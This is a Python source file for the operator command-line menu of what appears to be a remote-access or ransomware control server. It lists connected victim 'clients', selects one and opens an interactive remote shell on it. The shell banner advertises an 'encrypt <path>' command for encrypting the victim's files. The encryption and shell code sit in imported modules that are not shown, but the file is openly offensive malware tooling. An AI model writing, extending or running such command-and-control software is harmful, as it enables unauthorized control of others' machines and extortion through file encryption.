import shlex
from typing import Optional

from core.client_pool import list_clients, get_client_by_id
from core.shell import open_shell

selected_client_id = None


def get_prompt():
    global selected_client_id
    if selected_client_id:
        return f"[cli:{selected_client_id}] > "
    return "[cli] > "


def get_shell():
    if not selected_client_id:
        print("[!] No client selected")
        return None

    client = get_client_by_id(selected_client_id)
    client_sock = client["sock"]

    try:
        print(
            f"[*] Starting shell with client {selected_client_id}. \nType 'quit' to exit. Type 'encrypt <path>' to encrypt files"
        )
        open_shell(client_sock)
    except KeyboardInterrupt:
        print("[*] Keyboard interrupt")
    except Exception as e:
        print(f"[!] Error: {e}")


def select_client(cmd: str) -> Optional[dict]:
    global selected_client_id

    try:
        cmd_args = shlex.split(cmd)

        if len(cmd_args) != 2:
            print("[!] Usage: select <client_id>")
            return None

        client_id = cmd_args[1]
        client = get_client_by_id(client_id)

        if not client:
            print("[!] No such client")
            return None

        selected_client_id = client_id
        print(f"[*] Client {client_id} selected")
        return client

    except Exception as e:
        print(f"[!] Error: {e}")
        return None


def unselect_client():
    global selected_client_id
    if selected_client_id:
        print(f"[*] Client {selected_client_id} unselected")
        selected_client_id = None
        return
    print(f"[*] No client selected")


def get_clients():
    clients = list_clients()
    if not clients:
        return "[*] No clients found"

    result = []
    for cid, data in clients.items():
        result.append(f"{cid} -> {data.get('address')}")

    return "\n".join(result)


def get_help():
    help_text = """
    Usage:

    list                     - list all connected clients
    select <client_id>       - select a client for interaction
    unselect                 - unselect current client
    shell                    - open interactive shell with selected client
    help                     - show this help
    quit                     - exit CLI
    """
    return help_text


def run_cli_menu():
    print(get_help())

    while True:
        try:
            cmd = input(get_prompt()).strip().lower()

            if not cmd:
                continue

            if cmd == "quit":
                break

            elif cmd == "list":
                print(get_clients())

            elif cmd == "help":
                print(get_help())

            elif cmd.startswith("select"):
                select_client(cmd)

            elif cmd == "unselect":
                unselect_client()

            elif cmd == "shell":
                get_shell()

            else:
                print(f"[!] Unknown command: {cmd}")
                print("Type 'help' for available commands")

        except KeyboardInterrupt:
            print("\n[*] Exiting...")
            break
        except Exception as e:
            print(f"[!] CLI error: {e}")


if __name__ == "__main__":
    run_cli_menu()
